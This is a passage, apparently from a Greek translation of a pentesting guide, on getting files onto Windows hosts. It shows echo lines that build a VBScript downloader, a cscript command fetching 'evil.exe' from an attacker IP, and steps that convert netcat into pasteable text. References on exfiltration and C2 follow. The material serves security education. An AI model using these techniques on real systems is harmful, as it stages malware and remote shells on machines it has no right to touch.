echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Το πρόγραμμα `debug.exe` όχι μόνο επιτρέπει την επιθεώρηση δυαδικών αρχείων, αλλά έχει και τη **δυνατότητα ανακατασκευής τους από δεκαεξαδικά δεδομένα**. Αυτό σημαίνει ότι, παρέχοντας τα δεκαεξαδικά δεδομένα ενός δυαδικού αρχείου, το `debug.exe` μπορεί να δημιουργήσει το αρχείο. Ωστόσο, είναι σημαντικό να σημειωθεί ότι το debug.exe έχει **περιορισμό στη συναρμολόγηση αρχείων μεγέθους έως 64 KB**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Στη συνέχεια, αντιγράψτε και επικολλήστε το κείμενο στο κέλυφος των Windows και θα δημιουργηθεί ένα αρχείο με όνομα nc.exe.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Μεταφορά αρχείων στα Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Δημόσιο DNS της Google - DNS μέσω HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Backend `crypt` του Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Το Discord ως C2 και τα ίχνη που αφήνουν πίσω τα αποθηκευμένα δεδομένα](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – Εκτέλεση webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord Forensic Suite (αναλυτής cache)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Μεταφόρτωση αντικειμένων με προϋπογεγραμμένα URL - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Εκμετάλλευση της λειτουργίας Server Preferred Address του QUIC για επιθέσεις εξαγωγής δεδομένων](https://arxiv.org/abs/2505.05292)
- [10] [Τοποθέτηση blob (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Τεκμηρίωση του Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – Έρευνα για τα RubyGems και RubyDoc](https://www.rubyhack.ai/)
- [13] [JFrog Security Research – Ανάλυση του GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API του RubyGems.org – μέθοδοι gem και webhook](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – Το 3AM πλήττει ευρωπαϊκά σχολεία](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag: Orcs στα σύνορα (λευκή βίβλος)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [ESET Research - Gorbag: Orcs στα σύνορα συλλέγουν πληροφορίες από την Ουκρανία](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [Bot API του Telegram – αποστολή εγγράφου](https://core.telegram.org/bots/api#senddocument)
